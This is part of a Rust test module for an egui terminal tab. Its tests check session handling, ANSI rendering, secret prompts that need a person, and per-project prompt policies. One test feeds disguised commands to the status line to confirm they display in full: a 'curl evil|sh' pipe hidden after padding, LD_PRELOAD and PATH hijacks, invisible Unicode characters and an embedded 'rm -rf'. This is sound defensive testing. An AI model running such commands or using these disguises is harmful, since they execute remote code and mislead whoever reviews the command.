        tab.poll(&ctx, false);
        assert_eq!(tab.sessions, vec![a, b], "the last list stays");
        assert_eq!(tab.selected.as_deref(), Some("t1"), "the selection stays");
    }

    /// #984: a failed output fetch is posted to the bottom bar, not dropped.
    #[test]
    fn a_failed_detail_fetch_goes_to_the_bottom_bar() {
        let ctx = egui::Context::default();
        let mut tab = TerminalTabState {
            listed_at: Some(Instant::now()),
            sessions: vec![summary(true, false, None)],
            selected: Some("t1".into()),
            ..TerminalTabState::default()
        };
        *tab.detail_slot.lock().unwrap() = Some(("t1".into(), Err("host unreachable".into())));
        tab.poll(&ctx, false);
        let feed = crate::activity::recent(&ctx);
        assert!(
            feed.iter()
                .any(|a| a.kind == crate::activity::ActivityKind::Error
                    && a.text.contains("host unreachable")),
            "{feed:?}"
        );
    }

    /// #984: a closed tab stays closed after the app restarts, per project.
    #[test]
    fn closed_tabs_stay_closed_after_a_restart() {
        let path = std::env::temp_dir().join(format!(
            "petard-terminal-closed-{}.json",
            std::process::id()
        ));
        let _ = std::fs::remove_file(&path);
        let mut done = summary(false, false, None);
        done.started_unix_ms = 7;
        let mut live = summary(true, false, None);
        live.id = "t2".into();
        live.started_unix_ms = 8;
        let open = |project: &str| {
            let mut s = TerminalTabState::default();
            s.set_closed_store(Some(path.clone()));
            s.set_project(Some(project), None);
            s.apply_list(vec![done.clone(), live.clone()]);
            s
        };
        let mut first = open("proj-a");
        assert!(first.close("t1"));
        drop(first);
        let again = open("proj-a");
        assert_eq!(
            again.sessions,
            vec![live.clone()],
            "closed before the restart"
        );
        let other = open("proj-b");
        assert_eq!(other.sessions.len(), 2, "another project keeps its tabs");
        let _ = std::fs::remove_file(&path);
    }

    /// #984 review: an empty poll in between does not bring a closed tab back.
    #[test]
    fn a_closed_tab_stays_closed_across_an_empty_poll() {
        let mut done = summary(false, false, None);
        done.started_unix_ms = 7;
        let mut s = TerminalTabState::default();
        s.apply_list(vec![done.clone()]);
        assert!(s.close("t1"));
        s.apply_list(Vec::new());
        s.apply_list(vec![done.clone()]);
        assert!(s.sessions.is_empty(), "the closed tab came back");
    }

    fn summary(running: bool, waiting: bool, human: Option<&str>) -> SessionSummary {
        SessionSummary {
            id: "t1".into(),
            command: "npm init".into(),
            running,
            waiting_for_input: waiting,
            needs_human: human.map(str::to_string),
            exit_code: Some(0),
            ..Default::default()
        }
    }

    #[test]
    fn status_reads_running_waiting_needs_you_and_exit() {
        assert_eq!(summary(true, false, None).status(), Status::Running);
        assert_eq!(summary(true, true, None).status(), Status::Waiting);
        assert_eq!(
            summary(true, true, Some("secret")).status(),
            Status::NeedsYou
        );
        assert_eq!(summary(false, false, None).status(), Status::Exited(0));
        let mut s = summary(false, false, None);
        s.exit_code = Some(2);
        assert_eq!(s.status().label(), "exited 2");
        s.stopped = true;
        assert_eq!(s.status(), Status::Stopped);
    }

    #[test]
    fn attention_prefers_a_prompt_that_needs_you() {
        let mut state = TerminalTabState::default();
        assert_eq!(state.attention(), None);
        state.sessions = vec![summary(false, false, None), summary(true, false, None)];
        assert_eq!(state.attention(), Some(Status::Running));
        state.sessions.push(summary(true, true, None));
        assert_eq!(state.attention(), Some(Status::Waiting));
        state
            .sessions
            .insert(0, summary(true, true, Some("host_key")));
        assert_eq!(state.attention(), Some(Status::NeedsYou));
    }

    fn lines(tr: &Transcript) -> Vec<String> {
        tr.visible().iter().map(Line::text).collect()
    }

    #[test]
    fn ansi_colors_become_spans_and_other_escapes_vanish() {
        let mut tr = Transcript::default();
        tr.push("stdout", "ok \u{1b}[31merr\u{1b}[0m done\u{1b}[2K\r\n");
        let base = palette::CODE_TEXT;
        assert_eq!(
            tr.lines[0].spans,
            vec![
                Span {
                    text: "ok ".into(),
                    color: base,
                    bold: false
                },
                Span {
                    text: "err".into(),
                    color: palette::ROSE_TEXT,
                    bold: false
                },
                Span {
                    text: " done".into(),
                    color: base,
                    bold: false
                },
            ]
        );
        let mut tr = Transcript::default();
        tr.push(
            "stdout",
            "\u{1b}]0;title\u{7}a\u{1b}[1;32mb\u{1b}[22mc\u{1b}(Bd\n",
        );
        assert_eq!(lines(&tr), vec!["abcd"]);
        // stderr is rose and input muted unless a code says otherwise.
        tr.push("stderr", "warn\n");
        assert_eq!(tr.lines[1].spans[0].color, palette::ROSE_TEXT);
    }

    #[test]
    fn escapes_and_colors_survive_chunk_boundaries() {
        let mut tr = Transcript::default();
        tr.push("stdout", "ok \u{1b}[3");
        tr.push("stdout", "1mred");
        tr.push("stdout", " still\u{1b}[0m\n");
        assert_eq!(lines(&tr), vec!["ok red still"]);
        assert_eq!(tr.lines[0].spans[1].color, palette::ROSE_TEXT);
        assert_eq!(tr.lines[0].spans[1].text, "red still");
        // 256-color and background parameters are skipped whole.
        let mut tr = Transcript::default();
        tr.push(
            "stdout",
            "\u{1b}[38;5;31mx\u{1b}[48;5;32my\u{1b}[38;2;1;2;3mz\n",
        );
        assert!(tr.lines[0]
            .spans
            .iter()
            .all(|s| s.color == palette::CODE_TEXT));
        assert_eq!(lines(&tr), vec!["xyz"]);
    }

    #[test]
    fn a_lone_carriage_return_rewrites_the_line() {
        let mut tr = Transcript::default();
        tr.push("stdout", "10%\r50%\r");
        tr.push("stdout", "100%\r");
        tr.push("stdout", "\ndone\r\n");
        assert_eq!(lines(&tr), vec!["100%", "done"]);
    }

    #[test]
    fn quick_choices_follow_the_prompt() {
        assert_eq!(
            quick_choices("Continue? [Y/n]"),
            vec![("Yes", "y"), ("No", "n")]
        );
        assert_eq!(
            quick_choices("Are you sure (yes/no)?"),
            vec![("Yes", "yes"), ("No", "no")]
        );
        assert!(quick_choices("Name:").is_empty());
    }

    /// The Terminal as the dock draws it: the header's session tabs and gear, then the body.
    fn panel(ui: &mut Ui, t: &Tokens, state: &mut TerminalTabState) {
        ui.horizontal(|ui| {
            ui.set_height(shell::CONTROL_HEIGHT);
            header_controls(ui, t, state, crate::dock::DockHeaderSlot::Middle);
            header_controls(ui, t, state, crate::dock::DockHeaderSlot::Trailing);
        });
        show(ui, t, state);
    }

    fn texts_at(width: f32, state: &mut TerminalTabState) -> Vec<(String, egui::Rect)> {
        let ctx = egui::Context::default();
        let t = Tokens::default();
        let mut out = None;
        for _ in 0..2 {
            out = Some(ctx.run(
                egui::RawInput {
                    screen_rect: Some(egui::Rect::from_min_size(
                        egui::Pos2::ZERO,
                        Vec2::new(width, 700.0),
                    )),
                    ..Default::default()
                },
                |ctx| {
                    egui::CentralPanel::default().show(ctx, |ui| {
                        panel(ui, &t, state);
                    });
                },
            ));
        }
        out.unwrap()
            .shapes
            .iter()
            .filter_map(|c| match &c.shape {
                egui::Shape::Text(ts) => Some((
                    ts.galley.text().to_string(),
                    ts.galley.rect.translate(ts.pos.to_vec2()),
                )),
                _ => None,
            })
            .collect()
    }

    /// The tab at the dock's widths: sub-tabs, status, output, the prompt and its input
    /// row, nothing past the edge (#293).
    #[test]
    fn policy_phrases_split_at_commas_and_lines() {
        assert_eq!(
            parse_phrases(" Publish, deploy\nPUBLISH,, migrate the DB "),
            vec!["publish", "deploy", "migrate the db"]
        );
        assert!(parse_phrases(" , \n").is_empty());
        let view = PolicyView {
            all_prompts: false,
            phrases: vec!["publish".into(), "deploy".into()],
        };
        assert_eq!(parse_phrases(&view.phrases_text()), view.phrases);
    }

    /// #405 review: the policy is the person's, kept by the app per project. A project
    /// switch starts the tab over; a host that restarted (no policy set) gets the app's
    /// copy back; a save goes to the app to keep, under the project it was made in.
    #[test]
    fn the_app_keeps_each_projects_policy_and_restores_it() {
        let rules = PolicyView {
            all_prompts: true,
            phrases: vec!["publish".into()],
        };
        let mut state = TerminalTabState::default();
        state.set_project(Some("a"), Some(rules.clone()));
        state.policy.open = true;
        state.policy.draft_phrases = "publish, deploy".into();
        state.sessions = vec![summary(false, false, None)];

        // Another project: nothing of A's shows or saves there.
        state.set_project(Some("b"), None);
        assert!(!state.policy.open);
        assert!(state.policy.draft_phrases.is_empty());
        assert!(state.sessions.is_empty());
        // The same project again keeps the tab.
        state.policy.open = true;
        state.set_project(Some("b"), None);
        assert!(state.policy.open);

        // A failed status poll (no project) keeps the tab as it is.
        state.policy.draft_phrases = "deploy".into();
        state.set_project(None, None);
        assert!(state.policy.open);
        assert_eq!(state.policy.draft_phrases, "deploy");

        // The host restarted: it lists no policy set, and the app's copy goes back. (The
        // decision only: a test never posts to a host.)
        let mut state = TerminalTabState::default();
        state.set_project(Some("a"), Some(rules.clone()));
        assert!(state.wants_restore(false));
        assert!(!state.wants_restore(true), "the host has it");
        let mut bare = TerminalTabState::default();
        bare.set_project(Some("c"), None);
        assert!(!bare.wants_restore(false), "the app keeps none");
        bare.set_project(Some("c"), Some(PolicyView::default()));
        assert!(!bare.wants_restore(false), "a default copy is not sent");
        // A refused restore is not sent again until a person saves.
        *state.policy.slot.lock().unwrap() =
            Some((PolicyOp::Restore, Err("phrases must be strings".into())));
        state.poll_policy();
        assert!(!state.wants_restore(false));
        assert!(state.policy.message.as_ref().is_some_and(|(_, err)| *err));

        // A save comes back to the app under its project; a restore does not.
        *state.policy.slot.lock().unwrap() = Some((PolicyOp::Restore, Ok(rules.clone())));
        state.poll_policy();
        assert_eq!(state.take_saved_policy(), None);
        assert_eq!(state.policy.saved.as_ref(), Some(&rules));
        *state.policy.slot.lock().unwrap() = Some((PolicyOp::Save, Ok(rules.clone())));
        state.poll_policy();
        assert_eq!(state.take_saved_policy(), Some(("a".into(), rules)));
        assert_eq!(state.take_saved_policy(), None);
        assert!(state.wants_restore(false), "a save lifts the refusal");
    }

    /// The policy window, open with or without sessions, fits the dock's widths, is titled
    /// once, and says what always needs a person.
    #[test]
    fn the_policy_panel_fits_every_dock_width() {
        for width in [320.0_f32, 390.0, 620.0] {
            for with_session in [false, true] {
                let saved = PolicyView {
                    all_prompts: true,
                    phrases: vec!["publish".into()],
                };
                let mut state = TerminalTabState::default();
                if with_session {
                    state.sessions = vec![summary(false, false, None)];
                    state.selected = Some("t1".into());
                }
                state.policy.open = true;
                state.policy.draft_all = saved.all_prompts;
                state.policy.draft_phrases = saved.phrases_text();
                state.policy.saved = Some(saved);
                let texts = texts_at(width, &mut state);
                let has = |want: &str| texts.iter().any(|(s, _)| s.contains(want));
                for want in [
                    POLICY_TITLE,
                    "always need you",
                    "Every prompt needs you",
                    "Also when a prompt mentions",
                    "publish",
                    "Save",
                ] {
                    assert!(has(want), "{width} {with_session}: {want}: {texts:?}");
                }
                assert!(
                    texts
                        .iter()
                        .filter(|(s, _)| s.ends_with("olicy"))
                        .all(|(s, _)| s == POLICY_TITLE),
                    "the window's title names it; no second heading"
                );
                let top = |want: &str| texts.iter().find(|(s, _)| s.contains(want)).unwrap().1;
                assert!(
                    top("Also when a prompt mentions").top()
                        - top("Every prompt needs you").bottom()
                        >= 10.0,
                    "{width} {with_session}: groups have room between them"
                );
                for (s, r) in &texts {
                    assert!(
                        r.right() <= width + 0.5,
                        "{width} {with_session}: {s:?} clips at {}",
                        r.right()
                    );
                }
            }
        }
    }

    #[test]
    fn terminal_tab_fits_every_dock_width() {
        for width in [320.0_f32, 390.0, 620.0] {
            let mut done = summary(false, false, None);
            done.id = "t1".into();
            done.command = "cargo build".into();
            let mut waiting = summary(true, true, Some("secret"));
            waiting.id = "t2".into();
            waiting.command = "ssh-add".into();
            waiting.prompt = Some("Enter passphrase:".into());
            let mut state = TerminalTabState {
                sessions: vec![done, waiting],
                selected: Some("t2".into()),
                ..Default::default()
            };
            let mut tr = Transcript::default();
            tr.push(
                "stdout",
                "\u{1b}[32mloading key\u{1b}[0m\nEnter passphrase:",
            );
            state.transcripts.insert("t2".into(), tr);
            let texts = texts_at(width, &mut state);
            let has = |want: &str| texts.iter().any(|(s, _)| s.contains(want));
            for want in [
                "cargo",
                "ssh-add",
                "needs you",
                "loading key",
                "Waiting for input: Enter passphrase:",
                "Only you can answer a secret",
                "Secret (hidden, not kept)",
                "Send",
                "Enter",
                "Stop",
            ] {
                assert!(has(want), "{width}: {want}: {texts:?}");
            }
            assert!(!has("Hide input"), "{width}: a secret is always hidden");
            // Enter and Send sit on the answer's row, and nothing runs off the bottom.
            let at = |want: &str| texts.iter().find(|(s, _)| s == want).unwrap().1;
            let row = at("Secret (hidden, not kept)").center().y;
            for button in ["Enter", "Send"] {
                assert!(
                    (at(button).center().y - row).abs() < 3.0,
                    "{width}: {button} is on the answer row"
                );
            }
            for (s, r) in &texts {
                assert!(
                    r.bottom() <= 700.0 - ANSWER_BOTTOM_PAD + 0.5,
                    "{width}: {s:?} runs past the bottom at {}",
                    r.bottom()
                );
            }
            for (s, r) in &texts {
                assert!(
                    r.right() <= width + 0.5,
                    "{width}: {s:?} clips at {}",
                    r.right()
                );
            }

            // A y/n prompt the agent may answer offers Yes and No.
            let mut ask = summary(true, true, None);
            ask.prompt = Some("Proceed? [y/N]".into());
            let mut state = TerminalTabState {
                sessions: vec![ask],
                selected: Some("t1".into()),
                ..Default::default()
            };
            let texts = texts_at(width, &mut state);
            for want in [
                "waiting for input",
                "Yes",
                "No",
                "Hide input",
                "No output yet.",
            ] {
                assert!(
                    texts.iter().any(|(s, _)| s == want),
                    "{width}: {want}: {texts:?}"
                );
            }
        }
    }

    /// #295: middle-click closes a finished session's tab, for good; a running one stays.
    #[test]
    fn middle_click_closes_a_finished_session_tab() {
        let mut done = summary(false, false, None);
        done.id = "t1".into();
        done.command = "cargo build".into();
        done.started_unix_ms = 5;
        let mut live = summary(true, false, None);
        live.id = "t2".into();
        live.command = "npm test".into();
        let mut state = TerminalTabState {
            sessions: vec![done.clone(), live],
            selected: Some("t1".into()),
            ..Default::default()
        };
        state
            .transcripts
            .entry("t1".into())
            .or_default()
            .push("stdout", "ok\n");
        // Find the finished tab on screen and middle-click it.
        let ctx = egui::Context::default();
        let t = Tokens::default();
        let mut at = None;
        for pass in 0..3 {
            let mut input = egui::RawInput {
                screen_rect: Some(egui::Rect::from_min_size(
                    egui::Pos2::ZERO,
                    Vec2::new(390.0, 700.0),
                )),
                ..Default::default()
            };
            if let (1, Some(p)) = (pass, at) {
                for pressed in [true, false] {
                    input.events.push(egui::Event::PointerButton {
                        pos: p,
                        button: egui::PointerButton::Middle,
                        pressed,
                        modifiers: Default::default(),
                    });
                }
            }
            let out = ctx.run(input, |ctx| {
                egui::CentralPanel::default().show(ctx, |ui| panel(ui, &t, &mut state));
            });
            if pass == 0 {
                at = out.shapes.iter().find_map(|c| match &c.shape {
                    // The tab's title, cut to the tab's width.
                    egui::Shape::Text(ts) if ts.galley.text().starts_with("cargo") => {
                        Some(ts.galley.rect.translate(ts.pos.to_vec2()).center())
                    }
                    _ => None,
                });
                assert!(at.is_some(), "the finished tab is on screen");
            }
        }
        assert!(state.sessions.iter().all(|s| s.id != "t1"), "closed");
        assert!(!state.transcripts.contains_key("t1"));
        assert_eq!(state.selected.as_deref(), Some("t2"));
        assert!(!state.close("t2"), "a running session keeps its tab");
        // The next list from the host does not bring it back; a new session with the
        // same id after a host restart does show.
        assert!(state.closed.contains(&("t1".into(), 5)));
        let mut reborn = done.clone();
        reborn.started_unix_ms = 99;
        reborn.running = true;
        state.apply_list(vec![done.clone(), reborn.clone()]);
        assert_eq!(state.sessions, vec![reborn.clone()]);
    }

    /// A host restart reuses ids: the old session's output never shows under the new one,
    /// and a fetch that lands after its tab closed is dropped (#295 review).
    #[test]
    fn a_reused_id_never_shows_the_old_output() {
        let summary = |started: u64, running: bool| {
            serde_json::from_value::<SessionSummary>(json!({
                "id": "t1",
                "command": "make",
                "cwd": "/p",
                "running": running,
                "started_unix_ms": started,
            }))
            .unwrap()
        };
        let detail = |started: u64, running: bool, text: &str| Detail {
            summary: summary(started, running),
            chunks: vec![Chunk {
                seq: 0,
                stream: "stdout".into(),
                text: text.into(),
            }],
            next_seq: 1,
            truncated: false,
        };
        let mut state = TerminalTabState::default();
        state.apply_list(vec![summary(5, false)]);
        state.apply_detail("t1", detail(5, false, "OLD OUTPUT\n"));
        assert!(state.transcripts["t1"].complete);

        // The host restarted: t1 is a new, running session.
        state.apply_list(vec![summary(99, true)]);
        assert!(
            !state.transcripts.contains_key("t1"),
            "the old transcript is dropped"
        );
        assert_eq!(
            state.detail_due(true),
            Some(("t1".into(), 0)),
            "fetched anew"
        );
        // A late detail for the old session does not come back.
        state.apply_detail("t1", detail(5, false, "OLD OUTPUT\n"));
        assert!(!state.transcripts.contains_key("t1"));
        state.apply_detail("t1", detail(99, true, "new\n"));
        assert_eq!(state.transcripts["t1"].plain_text(), "new");
        assert_eq!(state.transcripts["t1"].started_unix_ms, 99);

        // A fetch that lands after the tab closed does not recreate the transcript.
        state.apply_list(vec![summary(99, false)]);
        assert!(state.close("t1"));
        state.apply_detail("t1", detail(99, false, "late\n"));
        assert!(state.transcripts.is_empty());
        assert!(state.sessions.is_empty());
    }

    #[test]
    fn find_is_case_insensitive() {
        assert_eq!(find_ranges("Error: error", "ERROR"), vec![0..5, 7..12]);
        // A letter whose lower case is longer still matches, at the right bytes.
        assert_eq!(find_ranges("\u{130}stanbul ok", "istanbul"), vec![0..9]);
        let mut tr = Transcript::default();
        tr.push("stdout", "err\u{1b}[31mor\u{1b}[0m\nERROR\n");
        assert_eq!(tr.count_matches("error"), 2, "a match across spans counts");
        assert!(find_ranges("abc", "").is_empty());
    }

    #[test]
    fn transcript_merges_new_chunks_and_clears_locally() {
        let mut tr = Transcript::default();
        let chunk = |seq: u64, text: &str| Chunk {
            seq,
            stream: "stdout".into(),
            text: text.into(),
        };
        let detail = |chunks: Vec<Chunk>, next: u64, running: bool| Detail {
            summary: summary(running, false, None),
            chunks,
            next_seq: next,
            truncated: false,
        };
        tr.merge(detail(vec![chunk(0, "a"), chunk(1, "b\n")], 2, true));
        // A refetch that overlaps adds only what is new.
        tr.merge(detail(vec![chunk(1, "b\n"), chunk(2, "c\n")], 3, true));
        assert_eq!(tr.plain_text(), "ab\nc");
        tr.clear_view();
        assert!(tr.visible().is_empty());
        tr.merge(detail(vec![chunk(3, "d\n")], 4, false));
        assert_eq!(tr.plain_text(), "d");
        assert!(tr.complete);
    }

    #[test]
    fn output_is_fetched_only_while_the_tab_shows_and_select_clears_the_input() {
        let mut state = TerminalTabState {
            sessions: vec![summary(true, false, None)],
            selected: Some("t1".into()),
            ..Default::default()
        };
        assert_eq!(state.detail_due(false), None);
        assert_eq!(state.detail_due(true), Some(("t1".into(), 0)));
        state.transcripts.entry("t1".into()).or_default().complete = true;
        assert_eq!(
            state.detail_due(true),
            None,
            "an ended session is not refetched"
        );
        state.input = "half typed".into();
        state.select("t2");
        assert!(state.input.is_empty());
    }

    /// The find count follows new output, the open line included, and starts over after
    /// a clear.
    #[test]
    fn the_find_count_follows_new_output() {
        let mut state = TerminalTabState {
            sessions: vec![summary(true, false, None)],
            selected: Some("t1".into()),
            find_open: true,
            find: "err".into(),
            ..Default::default()
        };
        let count = |state: &mut TerminalTabState| {
            texts_at(390.0, state);
            state.find_count.total
        };
        state
            .transcripts
            .entry("t1".into())
            .or_default()
            .push("stdout", "err 1\nok\n");
        assert_eq!(count(&mut state), 1);
        state
            .transcripts
            .get_mut("t1")
            .unwrap()
            .push("stdout", "err 2\nerr");
        assert_eq!(count(&mut state), 3, "new lines and the open line");
        state
            .transcripts
            .get_mut("t1")
            .unwrap()
            .push("stdout", "\rok\n");
        assert_eq!(count(&mut state), 2, "the open line was rewritten");
        let tr = state.transcripts.get_mut("t1").unwrap();
        assert_eq!(tr.count_matches("err"), 2);
        tr.clear_view();
        assert_eq!(count(&mut state), 0);
        state.find = "ok".into();
        state
            .transcripts
            .get_mut("t1")
            .unwrap()
            .push("stdout", "ok\n");
        assert_eq!(count(&mut state), 1);
    }

    /// At the cap every append trims; the count drops only the trimmed lines' matches and
    /// stays exact.
    #[test]
    fn the_find_count_stays_exact_across_trims() {
        let mut tr = Transcript::default();
        let mut count = FindCount::default();
        let line = format!("err {}\n", "x".repeat(1_000));
        for i in 0..1_000 {
            tr.push("stdout", &line);
            if i % 3 == 0 {
                tr.push("stdout", "ok\n");
            }
            tr.update_find_count("t1", "err", &mut count);
            if i % 97 == 0 || i == 999 {
                assert_eq!(count.total, tr.count_matches("err"), "after push {i}");
            }
        }
        assert!(tr.dropped > 0, "the log reached the cap");
        assert_eq!(
            count.counts.len() + 1,
            tr.lines.len() - tr.cleared_from,
            "one count per settled line, none rebuilt"
        );
        tr.clear_view();
        assert_eq!(tr.open_chars, 0);
        tr.update_find_count("t1", "err", &mut count);
        assert_eq!(count.total, 0);
    }

    /// Output with no newline still wraps into rows and is trimmed at the cap.
    #[test]
    fn a_line_without_newlines_is_split_and_trimmed() {
        let mut tr = Transcript::default();
        for _ in 0..50 {
            tr.push("stdout", &"x".repeat(10_000));
        }
        assert!(tr
            .lines
            .iter()
            .all(|l| l.text().chars().count() <= MAX_LINE_CHARS));
        assert!(tr.chars <= MAX_VIEW_CHARS, "{}", tr.chars);
        assert!(tr.truncated && tr.dropped > 0);
        let mut small = Transcript::default();
        small.push("stdout", "short, no newline");
        assert!(!small.truncated, "nothing was dropped");
    }

    /// A long log lays out only the rows in view.
    #[test]
    fn a_long_log_renders_only_its_visible_rows() {
        let mut tr = Transcript::default();
        for i in 0..20_000 {
            tr.push("stdout", &format!("\u{1b}[32mline {i}\u{1b}[0m\n"));
        }
        let mut state = TerminalTabState {
            sessions: vec![summary(true, false, None)],
            selected: Some("t1".into()),
            ..Default::default()
        };
        state.transcripts.insert("t1".into(), tr);
        let texts = texts_at(390.0, &mut state);
        let rows = texts.iter().filter(|(s, _)| s.starts_with("line ")).count();
        assert!(rows > 0 && rows < 200, "{rows} rows laid out");
        assert!(
            texts.iter().any(|(s, _)| s == "line 19999"),
            "pinned to the bottom"
        );
    }

    /// A session's tab title starts at its program: leading settings and `env` dropped,
    /// the program without its directory, on one line.
    #[test]
    fn session_tab_titles_start_at_the_program() {
        for (command, want) in [
            ("cargo  build\n --release", "cargo build --release"),
            ("CI=1 ./ci/step07.sh --fast", "step07.sh --fast"),
            (
                "/usr/bin/env CC=clang ./configure --prefix=/opt/x",
                "configure --prefix=/opt/x",
            ),
            ("make -j8 CFLAGS=-O2", "make -j8 CFLAGS=-O2"),
            ("A=1", "A=1"),
            ("", ""),
        ] {
            assert_eq!(tab_title(command), want, "{command:?}");
        }
    }

    /// The status area's command, as drawn: its rows' glyphs (what shows, not the text it
    /// was cut from), and how many rows it takes.
    fn shown_command(width: f32, command: &str) -> (Vec<String>, egui::Rect) {
        let mut s = summary(true, false, None);
        s.command = command.into();
        let mut state = TerminalTabState {
            sessions: vec![s],
            selected: Some("t1".into()),
            ..Default::default()
        };
        let ctx = egui::Context::default();
        let t = Tokens::default();
        let mut out = None;
        for _ in 0..2 {
            out = Some(ctx.run(
                egui::RawInput {
                    screen_rect: Some(egui::Rect::from_min_size(
                        egui::Pos2::ZERO,
                        Vec2::new(width, 700.0),
                    )),
                    ..Default::default()
                },
                |ctx| {
                    egui::CentralPanel::default().show(ctx, |ui| {
                        panel(ui, &t, &mut state);
                    });
                },
            ));
        }
        let missing: Vec<char> = ctx.fonts(|f| {
            ['\u{b7}', '\u{d7}', '\u{2026}']
                .into_iter()
                .filter(|&c| !f.has_glyph(&FontId::monospace(11.5), c))
                .collect()
        });
        assert!(
            missing.is_empty(),
            "the code font draws the padding marker and the cut: {missing:?}"
        );
        out.unwrap()
            .shapes
            .iter()
            .find_map(|c| match &c.shape {
                egui::Shape::Text(ts) if ts.galley.text().starts_with("$ ") => Some((
                    ts.galley
                        .rows
                        .iter()
                        .map(|r| r.glyphs.iter().map(|g| g.chr).collect())
                        .collect(),
                    ts.galley.rect.translate(ts.pos.to_vec2()),
                )),
                _ => None,
            })
            .expect("the command in the status area")
    }

    /// The status area shows the command exactly as it runs: settings such as
    /// `LD_PRELOAD=...`, `env` and the program's directory are never dropped there (only the
    /// tab title is short), a line break cannot hide a second line, an invisible character
    /// cannot pass for nothing, and space padding cannot push the rest out of view.
    #[test]
    fn the_status_line_shows_the_whole_command() {
        for command in [
            "LD_PRELOAD=/tmp/x.so ls",
            "/tmp/p/git status",
            "env PATH=/tmp/p:/usr/bin git push",
        ] {
            let (rows, _) = shown_command(620.0, command);
            assert_eq!(rows, vec![format!("$ {command}")], "{command:?}");
        }
        // Invisible characters are escaped, so they show.
        for (command, want) in [
            ("/tmp/p/gi\u{200B}t status", "$ /tmp/p/gi\\u{200b}t status"),
            ("git\u{200D} status", "$ git\\u{200d} status"),
            ("\u{FEFF}git status", "$ \\u{feff}git status"),
            ("ls \u{202E}txt.exe", "$ ls \\u{202e}txt.exe"),
            ("ls \u{2066}a\u{2069}", "$ ls \\u{2066}a\\u{2069}"),
            ("ls\u{2028}rm x\u{2029}", "$ ls\\u{2028}rm x\\u{2029}"),
            ("git\u{00A0}status", "$ git\\u{a0}status"),
            ("ls\nrm -rf x\t\u{7}", "$ ls\\nrm -rf x\\t\\u{7}"),
        ] {
            let (rows, _) = shown_command(620.0, command);
            assert_eq!(rows.concat(), want, "{command:?}");
        }
        assert_eq!(one_line("a \\b 'c'"), "a \\b 'c'");
        assert_eq!(
            one_line("a\u{b7}"),
            "a\\u{b7}",
            "a literal marker is escaped"
        );

        // Padding: the payload after 100 spaces is on screen, not only in the tooltip.
        let padded = format!("make build{}; curl evil|sh", " ".repeat(100));
        assert_eq!(
            one_line(&padded),
            "make build \u{b7}\u{d7}100 ; curl evil|sh"
        );
        for w in [320.0, 620.0] {
            let (rows, rect) = shown_command(w, &padded);
            let shown = rows.concat();
            assert!(shown.contains("curl evil|sh"), "{w}: {rows:?}");
            assert!(rect.right() <= w, "{w}: {rect:?}");
        }

        // A long command wraps to three lines, then ends in `…`.
        let long = format!("./configure {}", "--enable-feature-x ".repeat(40));
        let (rows, rect) = shown_command(620.0, &long);
        assert_eq!(rows.len(), COMMAND_MAX_ROWS, "{rows:?}");
        assert!(rows.last().unwrap().ends_with('\u{2026}'), "{rows:?}");
        assert!(rect.right() <= 620.0, "{rect:?}");
        let (rows, _) = shown_command(620.0, "make -j8 test");
        assert_eq!(rows, vec!["$ make -j8 test".to_string()]);
    }
}
